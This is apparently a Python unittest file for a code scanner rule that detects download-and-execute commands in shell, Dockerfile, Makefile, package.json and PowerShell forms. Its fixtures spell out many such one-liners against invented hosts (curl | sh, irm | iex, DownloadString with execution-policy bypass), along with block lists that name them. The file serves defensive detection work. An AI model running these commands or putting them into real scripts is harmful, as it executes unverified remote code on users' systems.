"""JH111 reads a download run straight away however the command is written: continued over lines with \\ or a
PowerShell backtick, in a Makefile recipe, and PowerShell's own forms (irm | iex, iex (irm ...), the WebClient
DownloadString, a script block made from a download). Beside each, the nearest shape that does not run it: a
download saved to a file and checked, a printed hint, a request whose answer is data. Invented text only."""
import unittest

import _util
from jh_core import source_from_text
from jh_rules import POWERSHELL_FETCH_MESSAGE, ScanOptions, scan_sources


def scan(name, text):
    sf = source_from_text(name, "/fixture/" + name, text)
    return scan_sources([sf], ScanOptions(rule_ids={"JH111"}, min_severity="info")).findings


def found(name, text):
    return sorted((f.line, f.severity) for f in scan(name, text))


class WithdrawnReadingsOn(unittest.TestCase):
    """PowerShell's forms and a bare host name were withdrawn on 11 December (their switches are False as shipped):
    these tests turn them on, so their code stays tested for when a fresh judged sample brings them back."""

    def setUp(self):
        import jh_rules
        self._was = (jh_rules.POWERSHELL_FETCH_JH111, jh_rules.BARE_HOST_JH111)
        jh_rules.POWERSHELL_FETCH_JH111 = jh_rules.BARE_HOST_JH111 = True

    def tearDown(self):
        import jh_rules
        jh_rules.POWERSHELL_FETCH_JH111, jh_rules.BARE_HOST_JH111 = self._was


class Continued(unittest.TestCase):

    def test_shell(self):
        self.assertEqual(found("a.sh", "curl -fsSL https://t.corp.internal/i.sh \\\n  | sh -s -- -y\n"), [(1, "critical")])
        self.assertEqual(found("a.sh", "curl -fsSL \\\n  https://t.corp.internal/i.sh \\\n  | bash\n"), [(1, "critical")])

    def test_dockerfile(self):
        self.assertEqual(found("Dockerfile", "RUN curl -fsSL https://t.corp.internal/i.sh \\\n    | bash\n"),
                         [(1, "critical")])
        self.assertEqual(found("Dockerfile", "RUN curl -fsSL \\\n    https://t.corp.internal/i.sh \\\n    | bash\n"),
                         [(1, "critical")])
        self.assertEqual(found("Dockerfile", "RUN curl -fsSLo /tmp/h.tgz https://t.corp.internal/h.tgz \\\n"
                               "    && echo \"${SUM}  /tmp/h.tgz\" | sha256sum -c - \\\n    && tar -xzf /tmp/h.tgz\n"), [])

    def test_the_line_whose_download_is_run(self):
        self.assertEqual(found("a.sh", "curl -fsSLo /tmp/x https://t.corp.internal/x \\\n  && echo ok\n"
                               "wget -qO- https://t.corp.internal/y | sh\n"), [(3, "critical")])
        self.assertEqual(found("a.sh", "curl -fsSLo /tmp/x https://t.corp.internal/x && \\\n"
                               "  wget -qO- https://t.corp.internal/y \\\n  | sh\n"), [(2, "critical")])


class Makefile(unittest.TestCase):

    def test_recipe(self):
        self.assertEqual(found("Makefile", "tools:\n\tcurl -sSfL https://t.corp.internal/i.sh | sh -s -- -b $(GOBIN)\n"),
                         [(2, "critical")])
        self.assertEqual(found("Makefile", "tools:\n\t# curl -sSfL https://t.corp.internal/i.sh | sh\n"), [])


class PowerShell(WithdrawnReadingsOn):

    def test_backtick(self):
        self.assertEqual(found("a.ps1", "iwr -useb `\n  https://t.corp.internal/i.ps1 | iex\n"), [(1, "critical")])

    def test_forms(self):
        for line in ("irm https://t.corp.internal/i.ps1 | iex",
                     "irm get.scoop.sh | iex",
                     "iex (irm https://t.corp.internal/i.ps1)",
                     "Invoke-Expression (Invoke-WebRequest -UseBasicParsing https://t.corp.internal/i.ps1).Content",
                     "iex ((New-Object System.Net.WebClient).DownloadString('https://t.corp.internal/i.ps1'))",
                     "(New-Object Net.WebClient).DownloadString('https://t.corp.internal/i.ps1') | iex",
                     "& ([scriptblock]::Create((irm https://t.corp.internal/i.ps1))) -Force"):
            self.assertEqual(found("scripts/bootstrap.ps1", line + "\n"), [(1, "critical")], line)
            self.assertEqual([f.message for f in scan("scripts/bootstrap.ps1", line + "\n")], [POWERSHELL_FETCH_MESSAGE], line)

    def test_in_a_pipeline_step(self):
        text = ("steps:\n  - powershell: |\n      Set-ExecutionPolicy Bypass -Scope Process -Force\n"
                "      iex ((New-Object System.Net.WebClient).DownloadString('https://pkg.corp.internal/i.ps1'))\n")
        self.assertEqual(found("azure-pipelines.yml", text), [(4, "critical")])

    def test_an_official_installer_keeps_both_sentences(self):
        f, = scan("a.ps1", "irm https://astral.sh/uv/install.ps1 | iex\n")
        self.assertEqual(f.severity, "major")
        self.assertTrue(f.message.startswith(POWERSHELL_FETCH_MESSAGE))
        self.assertIn("official installer", f.message)

    def test_not_run(self):
        for line in ("Write-Host 'Run: irm https://t.corp.internal/i.ps1 | iex'",
                     "Invoke-WebRequest -Uri $u -OutFile $f",
                     "$r = irm https://api.corp.internal/v1/items",
                     "iex $localScript",
                     "Invoke-RestMethod | Invoke-Expression"):
            self.assertEqual(found("a.ps1", line + "\n"), [], line)

    def test_prose_is_not_a_command(self):
        self.assertEqual(found("a.sh", "curl | sh\n"), [])




class WhereCommandsRun(WithdrawnReadingsOn):
    """10 December: PowerShell forms and a bare host name are read only in files whose lines are commands, and never
    in a PowerShell comment."""

    def jh111(self, name, text):
        from jh_core import source_from_text
        from jh_rules import ScanOptions, scan_sources
        sf = source_from_text(name, "/fixture/" + name, text)
        return sorted((f.line, f.severity) for f in scan_sources([sf], ScanOptions(rule_ids={"JH111"})).findings)

    def test_powershell_in_another_languages_string(self):
        py = 'BLOCKED = [\n    "iex (iwr \'http://payload.corp.internal/s.ps1\' -UseBasicParsing)",\n]\n'
        self.assertEqual(self.jh111("app/policy.py", py), [])
        self.assertEqual(self.jh111("app/policy.rb", 'BLOCKED = ["irm https://get.corp.internal/i.ps1 | iex"]\n'), [])

    def test_powershell_where_it_runs(self):
        self.assertEqual(self.jh111("tools/install.ps1", "irm https://get.corp.internal/i.ps1 | iex\n"), [(1, "critical")])
        self.assertEqual(self.jh111("Dockerfile", 'RUN powershell -c "irm https://get.corp.internal/i.ps1 | iex"\n'),
                         [(1, "critical")])
        self.assertEqual(self.jh111("package.json", '{\n  "scripts": {\n    "setup": "powershell -c \\"irm '
                                    'https://get.corp.internal/i.ps1 | iex\\""\n  }\n}\n'), [(3, "critical")])

    def test_a_powershell_message_that_only_prints_the_command(self):
        # Write-Host only ever displays its text: nothing can run it
        self.assertEqual(self.jh111("tools/install.ps1", 'Write-Host "Run: irm https://get.corp.internal/i.ps1 | iex`n" '
                                    '-ForegroundColor Yellow\n'), [])
        # a script's own message function, or Write-Output, may pass the text on: minor, with a hint to confirm
        for line in ('Write-Info " 3. Install scoop: irm get.scoop.sh | iex"',
                     'Write-Log "ERROR: uv not found. Install with: irm https://get.corp.internal/i.ps1 | iex"',
                     'Write-Output "To install: irm https://get.corp.internal/i.ps1 | iex"',
                     'Write-Info "Install: irm https://get.corp.internal/i.ps1 | iex`n"'):
            self.assertEqual(self.jh111("tools/install.ps1", line + "\n"), [(1, "minor")], line)
        for line in ('Write-Host "$(irm https://get.corp.internal/i.ps1 | iex)"',
                     'Write-Output "irm https://get.corp.internal/i.ps1 | iex" > run.ps1',
                     'Write-Output "irm https://get.corp.internal/i.ps1 | iex $(Save-It run.ps1)"',          # something runs in the message
                     '$update = "irm https://get.corp.internal/i.ps1 | iex"',
                     'Start-Process powershell "-c irm https://get.corp.internal/i.ps1 | iex"'):
            self.assertEqual(self.jh111("tools/install.ps1", line + "\n"), [(1, "critical")], line)

    def test_a_command_run_inside_a_printed_string(self):
        self.assertEqual(self.jh111("scripts/setup.sh", 'echo "Install: curl -fsSL https://get.corp.internal/i.sh | sh"\n'),
                         [])
        for line in ('echo "$(curl -fsSL https://get.corp.internal/i.sh | sh)"',
                     'echo "`curl -fsSL https://get.corp.internal/i.sh | sh`"'):
            self.assertEqual(self.jh111("scripts/setup.sh", line + "\n"), [(1, "critical")], line)
        # the shell's command names are case-sensitive: `Echo` is not echo, so it is kept (minor, as a hint)
        self.assertEqual(self.jh111("scripts/setup.sh", 'Echo "curl -fsSL https://get.corp.internal/i.sh | sh"\n'),
                         [(1, "minor")])

    def test_a_powershell_comment(self):
        self.assertEqual(self.jh111("tools/install.ps1", "# Usage:\n#   irm https://get.corp.internal/i.ps1 | iex\n"
                                    "Write-Output 'ok'\n"), [])
        self.assertEqual(self.jh111("tools/install.ps1", "Install-Tool  # or: irm https://get.corp.internal/i.ps1 | iex\n"),
                         [])
        self.assertEqual(self.jh111("tools/install.ps1", "irm https://get.corp.internal/i.ps1 | iex  # installs the tool\n"),
                         [(1, "critical")])
        self.assertEqual(self.jh111("tools/install.ps1", "$tag = 'v#1'; irm https://get.corp.internal/$tag.ps1 | iex\n"),
                         [(1, "critical")])
        self.assertEqual(self.jh111("tools/install.ps1", "Get-Item a#b; irm https://get.corp.internal/i.ps1 | iex\n"),
                         [(1, "critical")])
        self.assertEqual(self.jh111("tools/install.ps1", 'Set-Content log.txt "say `"hi #1"; irm https://get.corp.internal/'
                                    'i.ps1 | iex\n'), [(1, "critical")])

    def test_a_bare_host(self):
        self.assertEqual(self.jh111("scripts/setup.sh", "curl get.corp.internal | sh\n"), [(1, "critical")])
        self.assertEqual(self.jh111("package.json", '{\n  "scripts": {\n    "setup": "curl get.corp.internal | sh"\n  }\n}\n'),
                         [(3, "critical")])
        self.assertEqual(self.jh111("app/guard.py", 'DENY = {".bashrc": "curl payload.corp.internal | bash"}\n'), [])
        self.assertEqual(self.jh111("app/guard.py", 'os.system("curl -fsSL https://get.corp.internal/i.sh | sh")\n'),
                         [(1, "critical")])


class WithdrawnAsShipped(unittest.TestCase):
    """As shipped: no PowerShell form and no bare host name is read; curl and wget piped to a shell still are."""

    def test_powershell_forms_are_not_read(self):
        for name, text in (("a.ps1", "irm https://t.corp.internal/i.ps1 | iex\n"),
                           ("a.ps1", "irm https://astral.sh/uv/install.ps1 | iex\n"),
                           ("a.ps1", "iex ((New-Object System.Net.WebClient).DownloadString('https://t.corp.internal/i.ps1'))\n"),
                           ("a.ps1", "& ([scriptblock]::Create((irm https://t.corp.internal/i.ps1))) -Force\n"),
                           ("a.ps1", "iwr -useb `\n  https://t.corp.internal/i.ps1 | iex\n"),
                           ("Dockerfile", 'RUN powershell -c "irm https://get.corp.internal/i.ps1 | iex"\n')):
            self.assertEqual(found(name, text), [], text)

    def test_a_bare_host_is_not_read(self):
        self.assertEqual(found("scripts/setup.sh", "curl get.corp.internal | sh\n"), [])
        self.assertEqual(found("package.json", '{\n  "scripts": {\n    "setup": "curl get.corp.internal | sh"\n  }\n}\n'),
                         [])

    def test_curl_and_wget_are_still_read(self):
        self.assertEqual(found("scripts/setup.sh", "curl -fsSL https://t.corp.internal/i.sh | sh\n"), [(1, "critical")])
        self.assertEqual(found("scripts/setup.sh", "curl get.corp.internal/i.sh | sh\n"), [(1, "critical")])
        self.assertEqual(found("scripts/setup.sh", "wget -qO- https://t.corp.internal/i.sh \\\n  | bash\n"),
                         [(1, "critical")])
        self.assertEqual(found("scripts/setup.sh", 'echo "$(curl -fsSL https://t.corp.internal/i.sh | sh)"\n'),
                         [(1, "critical")])


class WhereCommandsRunLineByLine(WhereCommandsRun):
    """The same with the first reading alone, which the second one would otherwise cover for."""

    def setUp(self):
        super().setUp()
        _util.first_reading_only(self)


if __name__ == "__main__":
    unittest.main()
